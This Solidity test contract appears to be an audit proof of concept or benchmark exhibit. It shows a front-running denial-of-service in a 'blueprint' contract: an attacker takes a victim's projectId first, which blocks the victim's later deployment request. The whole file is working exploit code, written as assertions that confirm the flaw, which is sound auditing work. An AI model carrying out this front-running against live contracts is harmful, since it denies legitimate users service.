// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_110_L11_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        address victim = address(0xBEEF);
        address attacker = address(0xA11CE);
        _attacker(attacker);

        // Direct claim: a project created via createProjectID cannot get a deployment request.
        vm.prank(victim);
        bytes32 pid = blueprint.createProjectID();

        vm.expectRevert(bytes("projectId already exists"));
        vm.prank(victim);
        blueprint.createProjectIDAndDeploymentRequest(pid, "base64Proposal", "https://server");

        // Front-run DoS: attacker occupies a fresh projectId before the victim's deployment request.
        bytes32 pidBefore = keccak256("pidBefore");
        bytes32 pidAfter = keccak256("pidAfter");

        vm.prank(victim);
        bool okBefore = _probe("deployRequest", address(blueprint), _deployCall(pidBefore));
        assertTrue(okBefore, "legitimate deployment request should succeed before attack");

        vm.prank(attacker);
        blueprint.createProjectIDAndProposalRequest(pidAfter, "base64RecParam", "https://server");

        vm.prank(victim);
        bool okAfter = _probe("deployRequest", address(blueprint), _deployCall(pidAfter));
        assertFalse(okAfter, "victim deployment request should be blocked after attacker occupies projectId");
    }

    function _deployCall(bytes32 pid) private pure returns (bytes memory) {
        return abi.encodeWithSignature(
            "createProjectIDAndDeploymentRequest(bytes32,string,string)",
            pid,
            "base64Proposal",
            "https://server"
        );
    }
}
